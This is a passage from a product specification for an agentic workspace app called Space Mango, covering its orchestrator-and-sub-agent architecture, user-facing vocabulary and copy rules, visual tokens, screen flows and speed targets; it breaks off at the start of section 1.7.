# Master Documentation: Space Mango V4 — Agentic Workspace OS Specification

> **Single Authorized Source of Truth**
> **Version:** 5.3.0 (Universal Zero-Touch Auto-Ontology `ONT-01`–`ONT-03` + `100`→`100,000+` Scale Architecture `SC-01`–`SC-02` + Automated Git-to-Cloud-Run CI/CD `OPS-01`–`OPS-02` + `v5.2` Fast Core App Builder `FB-01`–`FB-05` + Unified Petri Net Kernel `PK-00`–`PK-05`) · **Updated:** 03 December 2026 · **Status:** `OPS-01`–`OPS-02`, `SC-01`–`SC-02`, `ONT-01`–`ONT-03`, `FB-01`–`FB-05` & `PK-00`–`PK-05` implemented (`@space-mango/lite-ontology` `165`-line TypeScript engine + `auto-ontology.js`, `100k+` SSE/ACL/DB scalability hotfixes, keyless GitHub Actions → Cloud Run canary/rollback CD + `scripts/migrate-production.mjs` + Codex CLI harness wrappers, 53 reconciled `public` tables in Drizzle/SQL parity); V4.1 waves (`V41-00`..`V41-19`) DONE & Verified.
> **Core Engineering Principle:** **Adopt prebuilt, battle-tested, scalable stacks on ONE unified platform** — **Google Cloud Run + Cloud SQL PostgreSQL** (`cloudrun-service.yaml`, `cloudrun-worker.yaml`, Drizzle ORM `src/db/schema.ts`, with full `supabase/migrations/` DDL parity), `@space-mango/petri-kernel` (Lite Petri Net scheduler + 5 Agentic Lanes + 4 Future-Tier Seams), `@space-mango/lite-ontology` (Zero-Touch Auto-Ontology + OSI YAML/JSON import), `Vercel AI SDK` (`ai` + `@ai-sdk/code-mode`), `@space-mango/spec` (Unified JSON Block Tree + `defineBlock` Zod registry + `CompactBlueprint` + zero-eval `formula.ts`), `shadcn/ui`, and `Tiptap` — minimizing custom plumbing and preventing premature over-engineering.
> **Implementation Boundary:** Every capability is tagged **`[IMPLEMENTED]`**, **`[V4.1 BUILD TARGET]`**, **`[V4.2 BUILD TARGET]`**, **`[SUPERSEDED]`**, or **`[LEGACY — RETAIN SDK ONLY]`**.

## Table of Contents
1. [1. Vision & System Overview](#1-vision--system-overview) *(Non-negotiables, 8-term vocabulary, icons, screen flows, V4.0 evolution)*
2. [2. Architecture Diagram & Principal Architect Anti-Over-Engineering Audit](#2-architecture-diagram--principal-architect-anti-over-engineering-audit) *(Incl. **§2.5 Ground-Truth Drift Register `D1`–`D15`** & **§2.6 V5.1 Petri Kernel + Cloud Run Architecture**)*
3. [3. Module Definitions with Responsibilities](#3-module-definitions-with-responsibilities) *(Incl. `@space-mango/spec` `v5.2`, `@space-mango/lite-ontology`, `modules/ontology-runtime`, `intent-gate`, `query-connector`, `actionRunner`, `@space-mango/petri-kernel`, `modules/petri-runtime`, & §3.1 Future-Tier Seams)*
4. [4. Agent Registry & Deep Async Orchestration Runtime Review](#4-agent-registry--deep-async-orchestration-runtime-review) *(Incl. Nebula multi-turn tool runtime, **§4.6 Unified Petri Net Kernel**, **§4.7 V5.2 Fast `<20s` Builder**, & **§4.8 V5.3 Zero-Touch Auto-Ontology**)*
5. [5. API Contracts & Schemas](#5-api-contracts--schemas) *(`AppSpec`, `AppSpecDiff`, HTTP/SSE, Tier-B `MessageChannel` bridge, **§5.8 Petri SSE/Command**, **§5.9 V5.2 Formulas, Action Runner, Connectors & Remix**, & **§5.10 V5.3 Semantic Endpoints & 100k Scale Hardening**)*
6. [6. Data Ownership, Security & Pragmatic Scalable Database Architecture](#6-data-ownership-security--pragmatic-scalable-database-architecture) *(53 reconciled `public` tables in Drizzle + `supabase/migrations/` + 100% RLS)*
7. [7. Experimentation, Feature Flags & Clean Rebuild Execution Plan](#7-experimentation-feature-flags--clean-rebuild-execution-plan) *(Feature Flags §7.2, **V4.1 §7.5**, **V4.2 §7.6**, **Consumer Launch Gate §7.7**, **V5.2 §7.8**, & **V5.3 `OPS`/`SC`/`ONT` §7.9**)*
8. [8. Infrastructure, Deployment & Mandatory Verification Gate](#8-infrastructure-deployment--mandatory-verification-gate) *(Incl. **§8.1 Cloud Run + Cloud SQL Deployment Truth** & **§8.2 GitHub Actions → Cloud Run CI/CD & Codex Harness Scripts**)*
9. [9. Change Log with Version History](#9-change-log-with-version-history) *(Append-only immutable history)*

---

## 1. Vision & System Overview

**Space Mango** is a general-purpose **Agentic Workspace OS** for personal life, social groups, and businesses — built on one conviction: **Software should fit you — not the other way around.**

Users converse naturally with **Nebula** (the non-blocking central **Orchestrator**), and Nebula dispatches specialized **Background Sub-Agents** to dynamically synthesize versioned, navigable, minimizable, shareable, socially alive **Spaces** and **Cards** (including **Living Docs**, trackers, forms, tables, charts, and playful companions) backed by real Postgres data, deterministic rules, connected OAuth/MCP tools, and isolated Code Mode execution — with **zero hardcoded app categories** and **zero waiting lockups**.

### 1.1 Architectural Non-Negotiables
1. **Nebula Is Strictly an Orchestrator — NEVER a Blocking Builder**:
   - Nebula conducts fast, warm, 1–2 sentence conversational turns (clarifying intent, answering questions, tracking running jobs) and **immediately delegates** Space building, `AppSpec` diffing, analytics, and connector syncs to **Async Background Sub-Agents**.
   - Nebula immediately replies *"Building your \<Space\>…"* while the user keeps chatting, switching Spaces, editing Living Docs, or entering data inside other Cards — the user is **never stuck waiting**.
2. **One Unified Prebuilt Stack — Zero Dual-Cloud Over-Engineering**:
   - **Vercel + Supabase** is our single cloud stack. We do **NOT** run dual Code Mode clouds, Day-1 Neo4j/Graphiti sidecars, or Day-1 64-partition sharding before data scale demands it (see Principal Architect Anti-Over-Engineering Audit in Section 2.1).
3. **Zero Hardcoded App Categories**:
   - Never branch on domain keywords (`hasMeal`, `hasBudget`, `hasTrip`, etc.). Every Space is dynamically synthesized from user intent into a canonical versioned JSON **`SpaceDocument / AppSpec` (`v3.5`)**.
4. **Versioned JSON `AppSpec` + Clean Diffs (Never Generated React Code)**:
   - Spaces are versioned declarative JSON (`Entities + Docs + Actions + Queries + ApprovalRules + AiTasks + Navigable Cards composed from our typed Block Registry`).
   - On follow-up edits, the **Builder Sub-Agent** reads **`AppSpec v1`** and emits a validated **`AppSpecDiff`** patch to produce **`AppSpec v2`**.
   - **Additive-only schema evolution** keyed by immutable `fieldId` preserves 100% of existing business records in Postgres across unlimited iterations and rollbacks.
5. **In-House Typed Block Registry + `NebulaMessageBlocks` + Tiptap + shadcn/ui Surface Layer (Superseding Legacy Canvas Grammar)**:
   - **Nebula Layer**: Custom **`NebulaMessageBlocks`** (`ChatRuntime` adapter in V4.1) + **Vercel AI SDK (`ai`)** for typed multi-block SSE streaming (`action_card`, `question_card`, `build_card`, `poll_card`), message reactions, threaded replies, Stop/Retry, and persistent cross-Space threads.
   - **Card Surface Layer**: In-house **Typed Block Registry (`@space-mango/spec` + `BlockRenderer`)** + **shadcn/ui** (Tailwind v4, TanStack Table, Recharts). Legacy 26 Canvas grammar blocks are **retired** (`[LEGACY — RETAIN SDK ONLY]`); our unified JSON block tree delivers structured validation, progressive streaming, and clean composability with zero external generative-UI runtime lock-in.
   - **Living Docs Layer (No Separate "Doc Mode")**: **Tiptap (`@tiptap/react`)** styled with Space Mango's nested CSS tokens lets any Card (or Card View tab) act as a rich Living Document (headings, slash commands, checklists, tables, embedded live blocks from the same registry, collaborative optimistic locking, and Nebula co-editing).
6. **Single Hidden Code Mode Runtime (`@ai-sdk/code-mode` on Node 22+ QuickJS)**:
   - **Build / Shape Time**: 1-shot Structured JSON creates or diffs `AppSpec` inside an async Builder Sub-Agent.
   - **Daily Run Time (`$0 LLM`)**: CRUD, Living Doc editing, **manual `+ Add Card` / `+ New Doc Card` / `+ Add Tab` creation**, direct in-app data entry, search, filter, sort, pagination, tab navigation, minimize/expand, reactions, and declarative queries run deterministically against Postgres + our typed Block Registry/shadcn blocks with zero LLM calls.
   - **Chat Log History**: All personal `Chat` conversations (`nebula_threads` + `nebula_messages`) persist durably in Supabase Postgres and are browsable, searchable, reopenable, and deletable anytime via **`Chat → History` (thread switcher)** (strictly private to `owner_user_id`; shared `View together` session logs stay scoped to that Space).
   - **Hidden Code Mode**: **Vercel AI SDK Core Code Mode (`@ai-sdk/code-mode`)** runs inside our existing Node 22+ Vercel Functions (isolated QuickJS sandbox, zero extra cloud provider) for concurrent multi-entity reports, local filtering, and read-only OAuth/MCP connector joins; any proposed mutation pauses cleanly in Postgres `tasks` (`awaiting_approval`) routed to the Cross-Space Owner Inbox. Code Mode is **strictly internal** — never exposed in consumer UI.
7. **Navigable, Minimizable, Shareable, Fun & Socially Happening**:
   - Every Card/Space supports **3 clean states**: **Minimized Living Tile** (unique palette, logo/companion icon, live status line) ↔ **Calm Expanded Desk Card** (`[Logo] Title` left; ONLY `... | [ ] | ×` right; navigable tabs with live counters; direct `+ Add` data entry) ↔ **Fullscreen Focus**.
   - Hashed `/s/:token` Share links (`View`, `Can Use`, `Co-Edit`) + 1-click **"Make it yours" (Remix)** blueprint cloning (`0` private data/cards).
   - `$0 LLM` social warmth: playful Companion celebration blocks (`Cheer`, `Dance`, `High five`), emoji reactions on messages & rows, streak badges, live Supabase Realtime presence, and opt-in **View together** viewport sync.
8. **Temporal Hybrid Memory in Supabase Postgres 17**:
   - Unified Postgres memory (`memory_episodes` + `memory_edges` + `tsvector`/trigram FTS + bi-temporal `valid_from / valid_to / superseded_by_id` supersession; `pgvector` HNSW `[DEFERRED per OD-4 / V41-09]`) handles exact name/SKU recall, changing facts/corrections, and 1–2 hop cross-Space links with native RLS and zero external Neo4j/sidecar ops burden. Dormant `graphiti_status` outbox stays ready behind `ENABLE_ASYNC_GRAPHITI=false` for future enterprise 3+ hop deep-corpus tiers.

### 1.2 Locked User-Facing Vocabulary (8 Plain-English Terms)
*Strict brand rule (`.agents/skills/space-mango-design/SKILL.md`): Never expose internal engineering terms (`AppSpec`, `OpenUI`, `Code Mode`, `Sub-Agent`, `Tiptap`, `Smart Stage`, `Holo-Table`, `Gear 1/2`, `Whisper`, `Surface`, `Production Node`, `AI Action Node`, `Operator View`, `$0 AI cost` to staff, `Python Notebook`, `SQL`, `Graphiti`, `RLS`) or third-party trademarks (`J.A.R.V.I.S.`, `Copilot`) in user-facing UI.*

| User-Facing Term | Meaning | Replaces (Internal / Banned in UI) |
|---|---|---|
| **Space Mango** | The product & brand. | — |
| **Space** | A personal, household, friend-group, or business world. | Workspace, Applet, AppSpec |
| **Card** | Any living tool, doc, tracker, note, table, or chart inside a Space. | Surface, Living Note, Synthesis |
| **Nebula** | Your central assistant across all Spaces. | J.A.R.V.I.S., Copilot, Orchestrator |
| **Chat** | The expanded Nebula conversation panel (`NebulaMessageBlocks`). | Thread, Gear 2, Whisper |
| **Open / Hide** | Showing, minimizing, or hiding a Card on your desk (data stays live). | Summon, Tuck away, Mount |
| **Share** | Per-Card role access, invites, links, and **Make it yours**. | UMS, ACL, Remix Clone |
| **View together** | Optional live synced viewport with friends or teammates. | Realtime Broadcast, Joint Session |

### 1.2.1 User-Based Product Language & Messaging System
*Aligned with `.agents/skills/space-mango-design/SKILL.md` (*"Playful in its imagination. Serious in its simplicity."*): Every user-facing headline, button, status pill, empty state, and Nebula reply speaks in **human outcomes** using `"you"` rather than `"we"`, `"AI"`, or engineering mechanisms.*

#### A. Core Product Narrative (`Who → Why → What → How`)
| Layer | User-Based Product Language | Never Say (Tech / Hype Jargon) |
|---|---|---|
| **Who** | People with ideas, plans, households, friend groups, and businesses whose lives cross categories. | "Power users", "agent operators", "AI-native workflows" |
| **Why** | **"Your life doesn't fit in a chat."** / **"You were never meant to fit the software."** | "AI orchestration is fragmented across point tools" |
| **What** | **"Your own space for everything you want to do."** / **"An app is something you use. A space is something you make your own."** | "A next-gen agentic workspace OS with generative UI" |
| **How** | **Say what you want → Give it shape → Change it anytime → Make it yours.** | "1-shot AppSpec synthesis + QuickJS Code Mode + Postgres RLS" |
| **Signature** | **Nothing unnecessary. Everything possible. Unmistakably yours.** | "Revolutionary", "magical", "limitless AI" |

#### B. System-to-Human Copy Translation Matrix
| Underlying System Event | User-Facing Product Copy (UI & Nebula) | Banned Internal Phrasing |
|---|---|---|
| **Async Space/Card Build** | `"Shaping your <Name> Space… You can keep chatting or switch Spaces anytime."` | `"Dispatching Builder Sub-Agent"`, `"Running AppSpec synthesis"` |
| **Manual `$0-LLM` Card/Doc** | **`+ Add Card`** (`Note`, `Tracker`, `Checklist`) — `"Ready right away, no waiting."` | `"Zero-LLM deterministic mutation"`, `"createManualCard"` |
| **Draft / Concurrent Edit** | **`Review update`** · **`Update team`** \| **`Undo`** — `"Preview changes before everyone sees them."` | `"AppSpecDiff staged"`, `"baseRevisionNumber conflict"` |
| **Approval Pause (`awaiting_approval`)** | **`Needs your okay`** — `"Nebula prepared this change and paused so you stay in control."` | `"Code Mode write paused"`, `"Approval AST triggered"` |
| **Living Doc Co-Edit** | **`Apply`** \| **`Undo`** — `"Nebula suggested an update to your note. Nothing changes until you apply it."` | `"Tiptap AST patch"`, `"record_version optimistic lock"` |
| **QuickJS Cross-Card Summary** | `"Checked across your Cards — here's what stands out."` | `"Executed in isolated QuickJS Code Mode sandbox"` |
| **Temporal Memory Recall / Forget** | `"Remembered from earlier"` / **`Forget this`** — `"Update or remove anything Nebula remembers."` | `"Superseded memory_episode"`, `"Hybrid RRF vector recall"` |
| **Public `/s/:token` & Remix** | **`Make it yours`** — `"Copy this layout into your own Space with a clean slate."` | `"Clone AppSpec blueprint with 0 private space_records"` |
| **Role-Restricted Card** | `"Shared with you (selected Cards only)"` — private Cards stay invisible without noisy error banners. | `"Server-side ACL stripped"`, `"403 RLS policy denied"` |
| **Companion Card (`Sol`)** | `"Virtual companion · not a clinician or advisor"` (`Cheer`, `Dance`, `High five`) | `"Gamified AI persona"`, `"Mental health assistant"` |

#### C. Calm Error, Empty-State & Nebula Voice Rules
1. **Nebula Voice**: Warm, unhurried, 1–2 short sentences per turn. Acknowledge what the user asked, state what is happening or ready, and never narrate internal architecture.
2. **Conflict & Error Copy**: Never show raw HTTP codes (`409`, `403`, `500`), stack traces, or lock names. Use calm recovery copy:
   - Version conflict → `"Someone else just updated this note. Refresh to see their version or keep yours."`
   - Offline / flaky connection → `"Still saving your changes — we'll sync as soon as you're back online."`
   - Free-tier model delay → `"Nebula is taking a moment to reply. Your Cards and notes work normally meanwhile."`
3. **Empty States**: Always invite the first human step (`"No items yet — add your first one above"`), never a blank box or `"0 records in entity"`.

### 1.3 3-Tier Visual Icon Pool & 3-Level Nested Appearance Tokens

#### A. 3-Tier Visual Icon Pool (Brand + 22 Celestial Visual Assets + 100 App Icons)
All three icon tiers already exist in the repository and must be staged into `apps/space-mango-web/dist/` at build time (`scripts/copy-app-icons.js`):

1. **Tier 1 — Primary Brand Mark (`/brand/space-mango-orbit.png` & `space-mango-exact.svg`)**:
   - Used for Space Mango marketing/auth header, top-left pill fallback, Day-0 empty hero, and favicon.
2. **Tier 2 — 22 Celestial Icons Pool (`/assets/agent-icons/*.svg`, sourced from `apps/space-mango-web/design-libraries/space-mango-exact-icons/` [21 SVGs] + `/brand/space-mango-orbit.png`)**:
   - **Important clarification:** This is a **22-icon celestial design asset pool at our disposal** (NOT 22 agents!). Space Mango has only **1 Orchestrator (`Nebula`) + 2 Async Sub-Agents (`Builder`, `Code Mode Analyst`)**; the rest are fast deterministic tool calls or UI features that simply use these celestial icons as clean visual badges:
     - **Agent Logos (3)**: Nebula Orchestrator (`nebula.svg`), Builder Sub-Agent (`constellation.svg`), Code Mode Analyst Sub-Agent (`spiral-galaxy.svg`).
     - **Feature & Tool Badges (5)**: Connected Tools (`orbiting-satellite.svg`), Memory (`star-cluster.svg`), Approvals (`solar-eclipse.svg`), View Together (`binary-planets.svg`), Quick AI Action (`shooting-star.svg`).
     - **Reusable Companion, Celebration & Empty-State Emblems (14)**: `golden-star.svg`, `sun.svg`, `crescent-moon.svg`, `earth-like-planet.svg`, `ringed-planet.svg`, `ringed-planet-and-moon.svg`, `ringed-world.svg`, `striped-gas-giant.svg`, `cratered-moon.svg`, `cratered-asteroid.svg`, `meteor-shower.svg`, `supernova.svg`, `space-mango-exact.svg`, `space-mango-orbit.png`.
3. **Tier 3 — 100 Space & Card App-Purpose Icons (`/assets/app-icons/*.svg`, sourced from `design-libraries/space-mango-100-icons/` via `resources/app-icon-catalog.js`)**:
   - Gives every Space and every **Minimized Living Card Tile** a unique, recognizable logo!

#### B. 3-Level Nested Appearance Token System (Typed Block Registry + shadcn/Tailwind v4)
Appearance cascades cleanly across 3 nested CSS custom property scopes while guaranteeing WCAG AA contrast (`>= 4.5:1` body text, `#0F1D3A` / `#53627A` on warm light surfaces):
1. **Scope 1 — Space Theme (`data-space-theme`)**: Sets base canvas tone, typography, border radius scale, elevation shadow, and primary accent (`cream` default Space Mango warm editorial, `linen`, `studio`, `mono`, `mango`, `paper`, `forest`, `midnight`, plus validated Space-level brand accent palettes such as soft blush rose, coastal teal + sunrise orange).
2. **Scope 2 — Card Surface Variant (`data-card-surface`)**: Each Card (Minimized Tile, Expanded Tracker, or Living Doc) inherits Scope 1 OR nests a complementary surface role (`default`, `elevated`, `tinted`, `subtle`, `contrast`).
3. **Scope 3 — Nested Block & Tiptap Emphasis (`primary` | `supporting` | `secondary` | `positive` | `warning` | `danger`)**: Every registered Block, shadcn, and Tiptap primitive consumes semantic CSS custom properties (`--sm-bg`, `--sm-surface`, `--sm-surface-nested`, `--sm-ink`, `--sm-ink-muted`, `--sm-accent`, `--sm-border`, `--sm-radius`) — never arbitrary raw LLM CSS.

### 1.4 Reference Screen Flows & Visual UX Blueprint (Embedded Development Reference)

#### 1.4.1 Updated Space Mango V3.5 Canonical Screens — Visually Audited & Approved (`projects/11419025713393010544`)
> **Visual QA Status: ALL 4 CANONICAL SCREENS PASSED.** Pure zero-chrome floating shell (top-left `Space ▾` pill, top-right `Share` pill, bottom floating `Nebula` bar), zero left sidebars, zero top navbars, zero overlapping elements, zero banned developer/trademark jargon, WCAG AA contrast verified.

| A. Minimized Living Tiles + Calm Navigable Card *(PASS)* | B. Living Doc Card (Tiptap) + Playful Companion Card *(PASS)* |
|---|---|
| ![Minimized Living Tiles and Calm Navigable Card](docs/assets/stitch/v35-01-tiles-and-calm-card.png) | ![Living Doc Card and Sol Companion Card](docs/assets/stitch/v35-02-living-doc-and-companion.png) |
| Zero-chrome floating shell; left soft-tinted Minimized Living Tiles (`Ready to check in`, `3 items this week`); right Calm Expanded Card (`... \| [ ] \| ×`, live count tabs, `+ Add a task`, sunrise empty state); bottom Nebula pill. | Zero-chrome floating shell; wide Tiptap Living Doc Card (`First Week in Sancoale`, inline synced live metric bar, interactive checkboxes, `Type / to insert…`) + right Sol Companion Card (`Virtual companion · not a clinician or advisor`, `Cheer \| Dance \| High five`, daily check-in). |

| C. Non-Blocking Nebula Chat + Async Build Pill + Mid-Chat Switch *(PASS)* | D. Public Share Link (`/s/:token`) & 1-Click "Make it yours" Remix *(PASS)* |
|---|---|
| ![Non-Blocking Nebula Chat and Async Sub-Agent Build](docs/assets/stitch/v35-03-nonblocking-nebula-chat.png) | ![Public Share Link and Make it yours Remix](docs/assets/stitch/v35-04-public-share-remix.png) |
| Zero-chrome floating shell; user switched to `Daily Stock` mid-chat (`Viewing: Daily Stock`, message reaction `✓ 1 → 2 replies`) while async Builder Sub-Agent card (`constellation` icon + `Building Goa Home Base…` + `Cancel`) runs in background without blocking Chat! | Clean public read-only view showing ONLY allowed public Cards, emoji reaction bar (`🥭 🎉 🔥 👏 \| + Send cheer`), zero private data/cards, and prominent mango **`Make it yours`** Remix buttons. |

#### 1.4.2 Historical Reference — Earlier Space Mango V3 Stitch Screens (Visual Audit Notes)
> **Audit Notes:** `v3-01` (Day-0), `v3-06` (Connected Tools & Approvals), and `v3-07` (Mobile Desk) are visually clean (simply replace `surfaces`/`Tuck away` with `Cards`/`Hide` in code). Archive renders `v3-04` (overlapping top-left/bottom bars + legacy labels), `v3-05` (legacy `$0 AI Cost`/`Operator View` badges), and `v3-08` (overlapping bottom chip + retired `Whisper`/`Nebula Thread` copy) are layout-concept references only — implement them strictly using the clean zero-overlap chrome of `v35-01`..`v35-04` and the locked 8-term vocabulary.

| 1. Day-0 Empty Space Desk | 2. Active Desktop Multi-Card Desk |
|---|---|
| ![Day-0 Empty Space Desk](docs/assets/stitch/v3-01-day0-empty-desk.png) | ![Active Desktop Multi-Card Desk](docs/assets/stitch/v3-02-active-desk-desktop.png) |
| Clean zero-chrome first-run entry with centered Space Mango orbit emblem, prompt input, and floating top-left `Space ▾` / bottom Nebula bar. | Side-by-side adaptive Cards on warm cream canvas (`#FAF7F0`), zero permanent sidebars, top-left `Space ▾` pill, top-right `Share` pill, bottom Nebula bar. |

| 3. Persistent Chat & Mid-Chat Space Switch | 4. Owner Selective Sharing & Per-Card ACLs |
|---|---|
| ![Persistent Chat & Mid-Chat Space Switch](docs/assets/stitch/v3-03-nebula-midchat-switch.png) | ![Owner Selective Sharing & Per-Card ACLs](docs/assets/stitch/v3-04-owner-sharing-acls.png) |
| Slide-out right-docked `Chat` (`NebulaMessageBlocks`) with `Viewing: <Space / Card>` chip while switching Spaces top-left without losing thread context. | Top-right `Share` popover configuring per-Card role access (`Owner / Co-editor / Team member / Viewer`), `/s/:token` links, and **Make it yours** Remix. |

| 5. Focused Team Member View | 6. Connected Tools & Approval Rules |
|---|---|
| ![Focused Team Member View](docs/assets/stitch/v3-05-team-member-view.png) | ![Connected Tools & Approval Rules](docs/assets/stitch/v3-06-connected-tools-approvals.png) |
| Clean role-scoped desk showing ONLY Cards permitted to the team member (owner-private Cards & entities stripped server-side + RLS). | Connected 13 OAuth/MCP tools + plain-English Approval Rules compiled to deterministic `<1ms` AST + Cross-Space Owner Approvals Inbox. |

| 7. Mobile Swipeable Space Desk | 8. Mobile Chat & Space Switch |
|---|---|
| ![Mobile Swipeable Space Desk](docs/assets/stitch/v3-07-mobile-desk.png) | ![Mobile Chat & Space Switch](docs/assets/stitch/v3-08-mobile-chat-switch.png) |
| Single focused Card / Minimized Tile on mobile with horizontal swipe pager, 44px+ touch targets, and thumb-friendly floating Nebula bar. | Full-height mobile `Chat` sheet preserving conversation while switching between Spaces seamlessly. |

#### 1.4.3 Competitor Reference Screenshots (Target Interaction Patterns to Adopt)

| Minimized Living Card Tile | Calm Expanded Navigable Surface | Playful Companion & Celebration | Non-Blocking Orchestrator Chat |
|---|---|---|---|
| ![Minimized Living Card Tile](docs/assets/reference/ref-1-minimized-tile.png) | ![Expanded Navigable App Surface](docs/assets/reference/ref-2-navigable-surface.png) | ![Playful Companion & Celebration Block](docs/assets/reference/ref-3-companion-celebration.png) | ![Non-Blocking Orchestrator Chat Flow](docs/assets/reference/ref-4-orchestrator-chat.jpg) |
| **Must Build:** Compact rounded tile with unique bespoke palette, unique Space/Card/Companion logo, short title, and live actionable status line (`"Ready to check in"`, `"3 items due"`). Click expands to Card; `[ ]` minimizes back to tile. | **Must Build:** Minimal header (`[Unique App Logo] Title` left; ONLY 3 circular buttons right: `...` menu, `[ ]` minimize/fullscreen, `×` hide), bespoke theme hero, navigable tabs with live counters (`Settling in (0)`), direct in-app `+ Add` CTA, encouraging empty state. | **Must Build:** Optional Companion identity (from 22 celestial icons + honest `"Virtual companion · not a clinician/advisor"` disclosure), soft tinted celebration card with interactive `$0-LLM` buttons (`Cheer`, `Dance`, `High five`, `"A little inspiration"`), scrollable daily log & pill nav below. | **Must Build:** Short 1–2 sentence clarifying questions, message reactions (`✅`) + threaded replies (`→ 2 replies`), instant `"Building your Goa home base."` handoff to async Builder Sub-Agent so user keeps chatting & navigating freely! |

#### 1.4.4 Complete End-to-End Screen Flow State Machine

```mermaid
stateDiagram-v2
  [*] --> MarketingOrAuth: Unauthenticated visitor
  [*] --> PublicShareView: Visits /s/:token (valid share link)

  MarketingOrAuth --> Day0Desk: Sign in (0 Spaces)
  MarketingOrAuth --> ActiveSpaceDesk: Sign in (>=1 Spaces)

  state "Default Authenticated Entry (V3 SpaceDesk — ?v2=1 legacy opt-in only)" as AuthEntry {
    Day0Desk --> NebulaChatDrawer: User describes goal in Day-0 hero OR Nebula bar
    NebulaChatDrawer --> AsyncBuildRunning: Nebula clarifies (if needed) & dispatches Builder Sub-Agent (<50ms)
    AsyncBuildRunning --> NebulaChatDrawer: User keeps chatting / switches Spaces (ZERO blocking!)
    AsyncBuildRunning --> MinimizedTilesView: Realtime push turns shaping tile into Ready Living Tile
    AsyncBuildRunning --> ActiveSpaceDesk: Auto-opens or 1-click Open on Space Desk

    ActiveSpaceDesk --> MinimizedTilesView: Click minimize [ ] on Card header (unique logo + live status)
    MinimizedTilesView --> ActiveSpaceDesk: Click Living Tile to expand Card

    ActiveSpaceDesk --> CardNavigation: Click section tabs with live counts / + Add entry / Living Doc edit / CardLink
    CardNavigation --> ActiveSpaceDesk: Deterministic $0-LLM update + Realtime sync

    NebulaChatDrawer --> DraftPreviewBanner: Builder Sub-Agent completes AppSpec v1 -> v2 Diff
    DraftPreviewBanner --> ActiveSpaceDesk: Click "Update team" (Publish) or "Undo" (Discard)
    NebulaChatDrawer --> ApprovalPause: Approval AST or Code Mode write awaits Owner approval
    ApprovalPause --> NebulaChatDrawer: Approve/Reject in Cross-Space Inbox -> commits cleanly

    ActiveSpaceDesk --> SpaceMenuPopover: Click top-left Space pill (Orbit / Space Icon)
    SpaceMenuPopover --> ActiveSpaceDesk: Switch Space / Open-Hide Cards / Version History / Memory / Connectors / Sign out

    ActiveSpaceDesk --> SharePopover: Click top-right Share pill
    SharePopover --> ViewTogetherActive: Toggle "View together" (Supabase Realtime Private Channel)
    SharePopover --> ApprovalInbox: Review pending Approval tasks across all Spaces
    SharePopover --> ShareLinkCreated: Copy /s/:token link (View / Can Use / Co-Edit + Remixable)
  }

  PublicShareView --> RemixFlow: Click "Make it yours"
  RemixFlow --> MarketingOrAuth: If unauthenticated (preserve remix token)
  RemixFlow --> ActiveSpaceDesk: Clones sanitized AppSpec (0 private data/cards) into user's account
```

### 1.5 Learnings from Previous Builds (V1/V2 & V3.1) — Permanently Encoded Guardrails
1. **Never over-engineer dual infrastructure**: One cloud stack (`Vercel` + `Supabase`) with one SDK (`Vercel AI SDK`) beats maintaining two clouds, two Code Mode engines, or premature Neo4j/sharding ops.
2. **Never block the user during builds**: Nebula MUST act strictly as a fast Orchestrator that dispatches async Sub-Agents and lets the user keep talking or switching Spaces immediately.
3. **Never use in-memory stores on Vercel Serverless**: Persist directly to **Supabase Postgres 17** via Supavisor `:6543` transaction pooling from Day 1 so nothing drops on cold starts.
4. **Never let frontend & backend contracts drift**: V3.1 hit `INVALID_MESSAGE_CONTENT` (`message` vs `content`), missing `sp.id` (`spaceId` vs `id`), missing top-level `reply`, and `saved` vs `committed`. Share strict Zod/TS schemas and run exact-payload E2E contract tests before every deploy.
5. **Never hardcode app categories or domain templates**: All Spaces are dynamically synthesized via structured LLM output.
6. **Wire default V3 entry + all 3 icon tiers from Day 1**: Never ship an orange CSS dot or leave users entering through legacy V2.
7. **Verify live end-to-end before declaring completion**: Root tests + E2E contract tests + Postgres RLS tests + Vite build + asset checks + real browser verification.

### 1.6 Structural Immunity to Code-Gen UI Bugs & Fast App-Generation Architecture (<6s Target)

#### Why Competitors Break Modals & Layouts (And Why Space Mango Cannot)
| Code-Gen Competitor Failure (Overlapping Transparent Modal) | Even After User Screenshot Fix (Clipped Bottom Fields) |
|---|---|
| ![Competitor Broken Transparent Modal](docs/assets/reference/ref-5-competitor-broken-modal.jpg) | ![Competitor Clipped Modal Form](docs/assets/reference/ref-6-competitor-fixed-modal.png) |
| **Root Cause:** Competitor LLM emits raw HTML/CSS/React JSX, forgetting opaque backdrop/portal `z-index` — forcing the user to debug with a screenshot. | **Root Cause:** Hand-generated modal still lacks a guaranteed scrollable viewport body + sticky Save/Cancel footer (`Main contractor` clipped off-screen). |

**Space Mango Structural Guarantee:** For Tier-A Cards (the default ~85%+ of workflows), the LLM **NEVER** emits HTML, CSS, Tailwind classes, z-index, or React modal JSX. It emits ONLY declarative `AppSpec` JSON blocks (`form`, `table`, `kanban`, `chart`, etc.) validated against our Zod Block Registry. All modals, sheets, backdrops (`@base-ui/react` Dialog Portal with opaque surface, `z-50`, `max-h-[85vh] overflow-y-auto`, sticky header + sticky Save/Cancel footer), responsive grids, and accessibility are **100% owned by pre-tested shadcn/ui + Block SDK components** — making overlapping/clipped modal bugs structurally impossible. *(Long-tail interactive UI uses isolated Tier-B `custom-widget` iframes per §1.7.C; Nebula also supports optional screenshot/image uploads for scanning or user-guided edits.)*

#### 6 Concrete Speed Levers — Minimizing Build Time (Target: `<1.5s` First Paint, `3–6s` Full Usable Space; instrumented in `V41-05`)
1. **6–10× Smaller Output Footprint**: Declarative `AppSpec` JSON emits **~400–900 tokens** instead of 4,000–8,000 tokens of raw React/HTML/CSS code.
2. **1-Shot Structured Output (`streamObject`)**: Single LLM round-trip creates entities, queries, and Cards together — zero 5-step waterfall (`planner → schema → screen1 → screen2 → repair`).
3. **Progressive Stream-to-Desk**: Space shell (name, icon, theme, Card header) paints within the first ~100 tokens (`<1.5s`), while partial `blocks[]` stream progressively into our Block Renderer.
4. **Tiny `AppSpecDiff` Patches for All Edits (`v1 → v2`)**: Adding fields/tabs/docs emits only **~80–150 tokens** (`<2s`) instead of regenerating the whole app.
5. **Host-Supplied Standard Chrome (`0` LLM Tokens)**: Modals, scroll containers, sticky form footers, validation, search bars, pagination, CSV export, empty states, and 3-button Card headers are injected deterministically by our Block SDK components in `<1ms`.
6. **Non-Blocking Async Dispatch**: Nebula answers in `<1s` and hands off generation to the background Builder Sub-Agent so perceived wait time stays near zero.

### 1.7 Space Mango V4.0 Evolution — Wabi v0.1.35 Reverse-Engineering Synthesis & Hybrid Two-Tier UI Strategy

#### A. Static REA Reference Baseline *(Honest Scope Boundary)*
